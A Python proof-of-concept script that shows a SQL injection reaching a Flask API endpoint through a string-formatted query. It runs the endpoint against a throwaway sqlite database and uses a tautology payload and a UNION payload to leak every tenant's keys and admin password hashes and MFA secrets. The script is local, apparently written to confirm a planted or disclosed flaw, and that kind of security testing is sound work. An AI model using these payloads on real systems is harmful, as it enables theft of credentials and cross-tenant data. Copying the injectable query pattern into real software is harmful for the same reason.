"""
PoC: reachable SQL injection in Nimbus /v1/keys/search -> keys.find_by_owner_sql

Before the v1.1 wiring, find_by_owner_sql() had no caller, so the injectable sink
(api/keys.py: "SELECT * FROM keys WHERE owner = '%s'" % owner) was dead code. The
/v1/keys/search route added in api/app.py now passes the raw `owner` query param
straight into it, making the injection reachable over HTTP.

Run:  python3 -I poc/sqli_keys_search.py   (from the repo root)

Stands up a throwaway sqlite DB with the legitimate `keys` table AND a sensitive
`users` table, points NIMBUS_DB at it, and drives the real Flask route with the test
client (no network listener). Exits non-zero if any stage fails to behave as expected.
"""
import os
import sqlite3
import sys
import tempfile

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
API_DIR = os.path.join(REPO, "api")

work = tempfile.mkdtemp(prefix="nimbus-poc-")
db_path = os.path.join(work, "keys.db")

con = sqlite3.connect(db_path)
con.executescript(
    """
    CREATE TABLE keys  (owner TEXT, id TEXT, plan TEXT, token TEXT);
    CREATE TABLE users (username TEXT, pw_hash TEXT, role TEXT, mfa_secret TEXT);
    INSERT INTO keys VALUES ('alice','k-alice','free','sk-nimbus-free-alice01');
    INSERT INTO keys VALUES ('bob',  'k-bob',  'pro', 'sk-nimbus-pro-bob0002');
    INSERT INTO keys VALUES ('carol','k-carol','free','sk-nimbus-free-carol03');
    INSERT INTO users VALUES ('admin','5f4dcc3b5aa765d61d8327deb882cf99','superadmin','JBSWY3DPEHPK3PXP');
    INSERT INTO users VALUES ('oncall','e99a18c428cb38d5f260853678922e03','internal','KRSXG5CTMVRXEZLU');
    """
)
con.commit()
con.close()

os.environ["NIMBUS_DB"] = db_path
os.environ["NIMBUS_KEYFILE"] = os.path.join(work, "does-not-exist.json")

sys.path.insert(0, API_DIR)
from app import app  # noqa: E402

client = app.test_client()


def call(label, owner):
    r = client.get("/v1/keys/search", query_string={"owner": owner})
    body = r.get_json()
    print(f"\n### {label}")
    print(f"    GET /v1/keys/search?owner={owner!r}")
    print(f"    HTTP {r.status_code}  count={body.get('count')}")
    for row in body.get("rows", []):
        print(f"      {row}")
    return body


print("=" * 72)
print("Nimbus /v1/keys/search  -  SQL injection PoC")
print("=" * 72)

benign = call("1. BENIGN  - a normal owner filter", "alice")
assert benign["count"] == 1, "benign filter should return exactly alice's one key"

taut = call("2. INJECTION (tautology) - dump every tenant's keys", "' OR '1'='1")
assert taut["count"] == 3, "tautology should leak all 3 owners' keys across tenants"

union = call(
    "3. INJECTION (UNION) - exfiltrate the users credential table via the keys endpoint",
    "' UNION SELECT username, pw_hash, role, mfa_secret FROM users --",
)
leaked = {tuple(r) for r in union["rows"]}
assert ("admin", "5f4dcc3b5aa765d61d8327deb882cf99", "superadmin", "JBSWY3DPEHPK3PXP") in leaked, \
    "UNION should pull the admin credential row out through the keys search endpoint"

print("\n" + "=" * 72)
print("RESULT: all three assertions passed - the planted SQLi is reachable over HTTP.")
print("=" * 72)
